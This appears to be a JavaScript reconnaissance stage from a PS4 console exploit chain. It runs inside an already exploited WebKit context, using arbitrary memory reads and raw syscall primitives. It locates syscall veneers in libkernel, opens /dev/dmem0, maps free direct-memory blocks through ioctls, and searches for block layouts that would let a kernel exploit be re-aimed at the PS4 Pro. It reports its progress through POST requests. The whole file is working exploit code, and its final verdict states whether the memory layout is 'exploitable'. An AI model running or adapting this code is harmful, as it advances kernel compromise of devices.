(function(){
  // PRO RECON -- read-only DMEM + physical memory survey for PS4 Pro.
  // Writes NOTHING to kernel memory. Maps the DMEM free-block layout,
  // measures the pool window, probes physical pages for content signatures,
  // and reports the Pro's memory geometry so the kernel exploit stage can
  // be re-aimed.
  //
  // Runs in the REPL eval scope: p, sc, callAddr, alloc, int64,
  // libkernelBase, off, webkitBase are all live from chain_afunix.js.

  var r = { stage: "pro-recon", model: null, fw: null };
  function CK(t, d) {
    try { var x = new XMLHttpRequest();
      x.open("POST", "t", true);
      x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
      x.send("PS4-PRO-RECON&tag=" + encodeURIComponent(t)
           + "&detail=" + encodeURIComponent(String(d)));
    } catch(e){}
  }

  var e = libkernelBase.add32(off.k__error);
  function E(){ var qq = callAddr(e); return p.read4(new int64(qq.lo, qq.hi))|0; }
  function h32(v){ return "0x" + (v >>> 0).toString(16); }
  function hx(hi,lo){ return "0x"+(hi>>>0).toString(16)+("00000000"+(lo>>>0).toString(16)).slice(-8); }

  // ---- veneer scanner (same as fire_bh) ----
  function veneerAt(rva){
    var a = libkernelBase.add32(rva>>>0), v = p.read8(a);
    if ((v.low & 0x00ffffff) !== 0xc0c748 || (v.hi >>> 24) !== 0x49) return null;
    var num = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
    var plain = p.read1(a.add32(12)) === 0x72 && p.read1(a.add32(13)) === 0x01
             && p.read1(a.add32(14)) === 0xc3;
    return { num: num, plain: plain, addr: a };
  }
  var WANT = { 5:null, 6:null, 20:null, 24:null, 54:null, 73:null };
  for (var rva = 0x10000; rva < 0x80000; rva += 8) {
    var vv = veneerAt(rva);
    if (vv && vv.plain && WANT.hasOwnProperty(vv.num) && WANT[vv.num] === null) WANT[vv.num] = vv;
  }
  var need = [5, 6, 20, 24, 54], miss = [];
  for (var i = 0; i < need.length; i++) if (!WANT[need[i]]) miss.push(need[i]);
  if (miss.length) { r.FATAL = "missing veneers: " + miss.join(","); return JSON.stringify(r); }

  r.pid = sc(20).i32 | 0;    // getpid
  r.uid = callAddr(WANT[24].addr).i32 | 0;
  r.fw = off.fw_status || "unknown";
  CK("BOOT", "pid=" + r.pid + " uid=" + r.uid);

  // ---- sysctl hw.model ----
  try {
    var CTL_HW = 6, HW_MODEL = 2;
    var mib = alloc(0x10), mval = alloc(0x100), mlen = alloc(8);
    mib.dv.setUint32(0, CTL_HW, true);
    mib.dv.setUint32(4, HW_MODEL, true);
    mval.u8.fill(0);
    mlen.dv.setUint32(0, 0x100, true); mlen.dv.setUint32(4, 0, true);
    // sysctl: syscall 202
    var sctl = sc(202, mib.addr, 2, mval.addr, mlen.addr, 0, 0);
    if (sctl.i32 >= 0) {
      var mdl = "";
      for (var mi = 0; mi < 0x100 && mval.u8[mi]; mi++) mdl += String.fromCharCode(mval.u8[mi]);
      r.model = mdl;
      CK("MODEL", mdl);
    } else {
      r.model = "sysctl-failed-errno-" + E();
      CK("MODEL", r.model);
    }
  } catch(ex) { r.model = "threw:" + ex; }

  // ---- kern.version ----
  try {
    var mib2 = alloc(0x10), kv2 = alloc(0x200), kl2 = alloc(8);
    mib2.dv.setUint32(0, 1, true);   // CTL_KERN
    mib2.dv.setUint32(4, 4, true);   // KERN_VERSION
    kv2.u8.fill(0);
    kl2.dv.setUint32(0, 0x200, true); kl2.dv.setUint32(4, 0, true);
    var sv2 = sc(202, mib2.addr, 2, kv2.addr, kl2.addr, 0, 0);
    if (sv2.i32 >= 0) {
      var kvs = "";
      for (var ki = 0; ki < 0x200 && kv2.u8[ki]; ki++) kvs += String.fromCharCode(kv2.u8[ki]);
      r.kern_version = kvs;
      CK("KERN-VERSION", kvs);
    }
  } catch(ex) { r.kern_version = "threw:" + ex; }

  // ---- hw.physmem ----
  try {
    var mib3 = alloc(0x10), pm3 = alloc(8), pl3 = alloc(8);
    mib3.dv.setUint32(0, CTL_HW, true);
    mib3.dv.setUint32(4, 5, true);    // HW_PHYSMEM
    pm3.u8.fill(0);
    pl3.dv.setUint32(0, 8, true); pl3.dv.setUint32(4, 0, true);
    var sv3 = sc(202, mib3.addr, 2, pm3.addr, pl3.addr, 0, 0);
    if (sv3.i32 >= 0) {
      var pmLo = pm3.dv.getUint32(0, true) >>> 0;
      var pmHi = pm3.dv.getUint32(4, true) >>> 0;
      var pmMB = Math.round((pmHi * 4294967296 + pmLo) / (1024 * 1024));
      r.physmem_bytes_lo = h32(pmLo);
      r.physmem_bytes_hi = h32(pmHi);
      r.physmem_MB = pmMB;
      CK("PHYSMEM", pmMB + " MiB (" + hx(pmHi, pmLo) + ")");
    }
  } catch(ex) { r.physmem = "threw:" + ex; }

  // ---- open /dev/dmem0 ----
  var PATH = alloc(0x20); PATH.u8.fill(0);
  var ps = "/dev/dmem0";
  for (var k = 0; k < ps.length; k++) PATH.u8[k] = ps.charCodeAt(k);
  var dfd = callAddr(WANT[5].addr, PATH.addr, 0, 0).i32 | 0;
  r.dmem0_fd = dfd;
  if (dfd < 0) { r.FATAL = "open /dev/dmem0 errno " + E();
    CK("FATAL", r.FATAL); return JSON.stringify(r); }
  CK("DMEM0", "fd=" + dfd);

  // ---- DMEM ioctl 0xC0208016 query helper ----
  var Q = alloc(0x40);
  function dq(sLo, sHi, eLo, eHi, al) {
    Q.u8.fill(0);
    Q.dv.setUint32(0x00, sLo >>> 0, true); Q.dv.setUint32(0x04, sHi >>> 0, true);
    Q.dv.setUint32(0x08, eLo >>> 0, true); Q.dv.setUint32(0x0c, eHi >>> 0, true);
    Q.dv.setUint32(0x10, al >>> 0, true);  Q.dv.setUint32(0x14, 0, true);
    var rc = callAddr(WANT[54].addr, dfd, 0xC0208016, Q.addr).i32 | 0;
    if (rc !== 0) return { rc: rc, errno: E() };
    var aLo = Q.dv.getUint32(0x00, true) >>> 0, aHi = Q.dv.getUint32(0x04, true) >>> 0;
    var zLo = Q.dv.getUint32(0x18, true) >>> 0, zHi = Q.dv.getUint32(0x1c, true) >>> 0;
    return {
      rc: 0, paLo: aLo, paHi: aHi, pa: hx(aHi, aLo),
      sizeLo: zLo, sizeHi: zHi,
      blk: (((aHi - 0x20) >>> 0) * 65536) + ((aLo >>> 16) >>> 0),
      nblk: (((zHi >>> 0) * 65536) + ((zLo >>> 0) >>> 16)) >>> 0
    };
  }
  function paOf(b) { return { lo: ((b & 0xFFFF) << 16) >>> 0, hi: (0x20 + (b >>> 16)) >>> 0 }; }
  function jFree(J) {
    var a = paOf(J);
    var z = dq(a.lo, a.hi, (a.lo + 0x10000) >>> 0, a.hi, 0x10000);
    return (z.rc === 0) && (z.blk === J);
  }

  // ===========================================================================
  // PHASE 1: FULL POOL WINDOW BISECTION [0, 0x300000)
  // ===========================================================================
  CK("PHASE1", "bisecting full pool window [0, 0x300000)");
  var runs = [], WL = [[0x000000, 0x300000]], guard = 0;
  while (WL.length > 0 && guard < 1200 && runs.length < 128) {
    guard++;
    var seg = WL.pop();
    if (seg[1] - seg[0] < 1) continue;
    var sA = paOf(seg[0]), eA = paOf(seg[1]);
    var q0 = dq(sA.lo, sA.hi, eA.lo, eA.hi, 0x10000);
    if (q0.rc !== 0 || q0.nblk === 0) continue;
    if (q0.blk < seg[0] || (q0.blk + q0.nblk) > seg[1]) continue;
    runs.push({ blk: h32(q0.blk), pa: q0.pa, nblk: q0.nblk, _lo: q0.blk });
    WL.push([seg[0], q0.blk]);
    WL.push([q0.blk + q0.nblk, seg[1]]);
  }
  runs.sort(function(a, b) { return a._lo - b._lo; });
  var totalFree = 0, largest = 0;
  for (var ri = 0; ri < runs.length; ri++) {
    totalFree += runs[ri].nblk;
    if (runs[ri].nblk > largest) largest = runs[ri].nblk;
  }
  r.dmem_map = {
    method: "bisection", ioctls: guard, n_runs: runs.length,
    total_free_blocks: totalFree, largest_run: largest,
    runs: runs.map(function(x) { return { blk: x.blk, nblk: x.nblk, pa: x.pa }; }),
    truncated: runs.length >= 128 || guard >= 1200
  };
  CK("DMEM-MAP", runs.length + " runs, " + totalFree + " free blocks, largest " + largest);
  for (var ri2 = 0; ri2 < runs.length; ri2++) {
    CK("DMEM-RUN", runs[ri2].blk + " +" + runs[ri2].nblk + " pa=" + runs[ri2].pa);
  }

  // ===========================================================================
  // PHASE 2: GATE REGION BISECTION PER SLAB GAP k=1..12
  // ===========================================================================
  CK("PHASE2", "bisecting gate bands k=1..12");
  var K_MAXGAP = 12, GRUNS_K = [], _gqk = [], _gqi = 0;
  for (var kGap = 1; kGap <= K_MAXGAP; kGap++) {
    var gBandLo = ((kGap * 0x2800 - 0x1040) * 64) >>> 0;
    var gWL = [[gBandLo, (gBandLo + 0x2500) >>> 0]], gRunsX = [], gGuard = 0;
    while (gWL.length > 0 && gGuard < 96 && gRunsX.length < 64) {
      gGuard++; _gqi++;
      var gseg = gWL.pop();
      if (gseg[1] - gseg[0] < 1) continue;
      var gsA = paOf(gseg[0]), geA = paOf(gseg[1]);
      var gq0 = dq(gsA.lo, gsA.hi, geA.lo, geA.hi, 0x10000);
      if (gq0.rc !== 0) continue;
      _gqk[kGap] = true;
      if (gq0.nblk === 0) continue;
      if (gq0.blk < gseg[0] || (gq0.blk + gq0.nblk) > gseg[1]) continue;
      gRunsX.push({ lo: gq0.blk, hi: gq0.blk + gq0.nblk - 1, n: gq0.nblk });
      gWL.push([gseg[0], gq0.blk]);
      gWL.push([gq0.blk + gq0.nblk, gseg[1]]);
    }
    gRunsX.sort(function(a, b) { return a.lo - b.lo; });
    GRUNS_K[kGap] = gRunsX;
  }
  var gateSummary = [], gateAnyRun = false;
  for (var ks = 1; ks <= K_MAXGAP; ks++) {
    var kr = GRUNS_K[ks] || [];
    if (kr.length) gateAnyRun = true;
    gateSummary.push("k" + ks + ":" + (_gqk[ks]
      ? (kr.length ? "[" + kr.map(function(x) { return h32(x.lo) + "+" + x.n; }).join(" ") + "]" : "none")
      : "noanswer"));
  }
  r.gate_bands = {
    method: "bisection", ioctls: _gqi, any_run: gateAnyRun,
    per_k: gateSummary
  };
  CK("GATE-BANDS", gateSummary.join("  "));

  // ===========================================================================
  // PHASE 2b: MODE-B GATE BANDS (kB=1..4, band kB*0xA0000 +0x40000)
  // ===========================================================================
  CK("PHASE2B", "bisecting mode-B bands kB=1..4");
  var K_BMAX = 4, BRUNS_K = [], _bqk = [], _bqi = 0;
  for (var kB = 1; kB <= K_BMAX; kB++) {
    var bBandLo = (kB * 0xA0000) >>> 0;
    var bWL = [[bBandLo, (bBandLo + 0x40000) >>> 0]], bRunsX = [], bGuard = 0;
    while (bWL.length > 0 && bGuard < 96 && bRunsX.length < 64) {
      bGuard++; _bqi++;
      var bseg = bWL.pop();
      if (bseg[1] - bseg[0] < 1) continue;
      var bsA = paOf(bseg[0]), beA = paOf(bseg[1]);
      var bq0 = dq(bsA.lo, bsA.hi, beA.lo, beA.hi, 0x10000);
      if (bq0.rc !== 0) continue;
      _bqk[kB] = true;
      if (bq0.nblk === 0) continue;
      if (bq0.blk < bseg[0] || (bq0.blk + bq0.nblk) > bseg[1]) continue;
      bRunsX.push({ lo: bq0.blk, hi: bq0.blk + bq0.nblk - 1, n: bq0.nblk });
      bWL.push([bseg[0], bq0.blk]);
      bWL.push([bq0.blk + bq0.nblk, bseg[1]]);
    }
    bRunsX.sort(function(a, b) { return a.lo - b.lo; });
    BRUNS_K[kB] = bRunsX;
  }
  var bSummary = [], bAnyRun = false;
  for (var bs = 1; bs <= K_BMAX; bs++) {
    var brx = BRUNS_K[bs] || [];
    if (brx.length) bAnyRun = true;
    bSummary.push("kB" + bs + ":" + (_bqk[bs]
      ? (brx.length ? "[" + brx.map(function(x) { return h32(x.lo) + "+" + x.n; }).join(" ") + "]" : "none")
      : "noanswer"));
  }
  r.mode_b_bands = {
    method: "bisection", ioctls: _bqi, any_run: bAnyRun,
    per_kB: bSummary
  };
  CK("MODE-B-BANDS", bSummary.join("  "));

  // ===========================================================================
  // PHASE 3: PRIME LANE SURVEY -- q=1..0x94, which q values have free blocks?
  // ===========================================================================
  CK("PHASE3", "surveying prime lanes q=1..0x94");
  var primeLanes = [], primeTotal = 0;
  for (var pq = 1; pq <= 0x94; pq++) {
    var pJ = pq * 64;
    if (jFree(pJ)) { primeLanes.push(pq); primeTotal++; }
  }
  r.prime_lanes = {
    total: primeTotal,
    q_values: primeLanes.map(function(x) { return h32(x); })
  };
  CK("PRIME-LANES", primeTotal + " free: q=" +
    primeLanes.map(function(x) { return h32(x); }).join(","));

  // ===========================================================================
  // PHASE 4: PLAN FEASIBILITY -- can we find (k, q, bo) for the gate?
  // ===========================================================================
  CK("PHASE4", "searching for valid (k, q, bo) gate triple");
  var Q_LO = 1, Q_HI = 0x94;
  var planFound = false, planK = -1, planQ = -1, planBo = -1, planJg = -1;
  for (var pk = 1; pk <= K_MAXGAP && !planFound; pk++) {
    for (var ppq = Q_LO; ppq <= Q_HI && !planFound; ppq++) {
      for (var pbo = 0; pbo <= 52 && !planFound; pbo++) {
        var idxA = pk * 0x2800 - 0x1041 + ppq;
        var Jg = idxA * 64 + pbo + 1;
        if (Jg < 0 || Jg >= 0x300000) continue;
        // the gate block must be in an enumerated free run
        var inRun = false;
        for (var pr = 0; pr < runs.length; pr++) {
          if (Jg >= runs[pr]._lo && Jg < runs[pr]._lo + runs[pr].nblk)
            { inRun = true; break; }
        }
        if (!inRun) continue;
        // live probe
        if (!jFree(Jg)) continue;
        planFound = true;
        planK = pk; planQ = ppq; planBo = pbo; planJg = Jg;
      }
    }
  }
  r.gate_plan = planFound
    ? { found: true, k: planK, q: h32(planQ), bo: planBo, Jg: h32(planJg) }
    : { found: false };
  CK("GATE-PLAN", planFound
    ? "FOUND k=" + planK + " q=" + h32(planQ) + " bo=" + planBo + " Jg=" + h32(planJg)
    : "NOT FOUND -- no valid (k,q,bo) in pool window");

  // ===========================================================================
  // PHASE 5: SWEEP BUDGET -- how many contiguous blocks can we get?
  // ===========================================================================
  var sweepPlans = [
    [1024, 0x10000], [512, 0x10000], [256, 0x10000],
    [128, 0x10000], [64, 0x10000]
  ];
  var bestSweep = null;
  for (var spi = 0; spi < sweepPlans.length && !bestSweep; spi++) {
    var ns = sweepPlans[spi][0], sp = sweepPlans[spi][1];
    // need: ns probes + overhead ~ns*0.15 + 1 freeB forge + 1 prime
    var need2 = Math.ceil(ns * 1.15) + 2;
    if (largest >= need2) bestSweep = { nsweep: ns, spacing: sp, need: need2, budget: largest };
  }
  r.sweep_budget = bestSweep || { nsweep: 0, note: "no run large enough for any plan" };
  CK("SWEEP-BUDGET", bestSweep
    ? "nsweep=" + bestSweep.nsweep + " spacing=" + h32(bestSweep.spacing)
      + " need=" + bestSweep.need + " budget=" + bestSweep.budget
    : "NO PLAN FITS -- largest run " + largest);

  // ===========================================================================
  // PHASE 6: paOf VALIDATION -- is the PA base 0x20_xxxx_xxxx correct on Pro?
  // ===========================================================================
  CK("PHASE6", "validating PA mapping");
  var paProbes = [];
  if (runs.length > 0) {
    // probe the first block of each of the first 8 runs
    var nProbe = Math.min(runs.length, 8);
    for (var ppi = 0; ppi < nProbe; ppi++) {
      var blk = runs[ppi]._lo;
      var pa = paOf(blk);
      // query the exact block to verify round-trip
      var rt = dq(pa.lo, pa.hi, (pa.lo + 0x10000) >>> 0, pa.hi, 0x10000);
      paProbes.push({
        blk: h32(blk), pa: hx(pa.hi, pa.lo),
        roundtrip: rt.rc === 0 && rt.blk === blk,
        returned_blk: rt.rc === 0 ? h32(rt.blk) : "err-" + rt.errno
      });
    }
  }
  r.pa_validation = paProbes;
  var allRT = paProbes.every(function(x) { return x.roundtrip; });
  CK("PA-VALID", allRT ? "ALL " + paProbes.length + " ROUND-TRIP OK"
    : "MISMATCH -- PA base 0x20 may be wrong on this model");

  // ===========================================================================
  // CLOSE dmem0
  // ===========================================================================
  callAddr(WANT[6].addr, dfd);
  CK("DMEM0-CLOSED", "fd=" + dfd);

  // ===========================================================================
  // SUMMARY
  // ===========================================================================
  r.pro_compatible = planFound && allRT && !!bestSweep;
  r.verdict = r.pro_compatible
    ? "DMEM layout is exploitable -- gate (k=" + planK + ",q=" + h32(planQ) + ") + sweep " + bestSweep.nsweep
    : "NEEDS ADJUSTMENT: "
      + (!planFound ? "no gate triple found; " : "")
      + (!allRT ? "PA mapping mismatch; " : "")
      + (!bestSweep ? "no sweep plan fits; " : "");
  CK("VERDICT", r.verdict);

  return JSON.stringify(r, null, 2);
})()
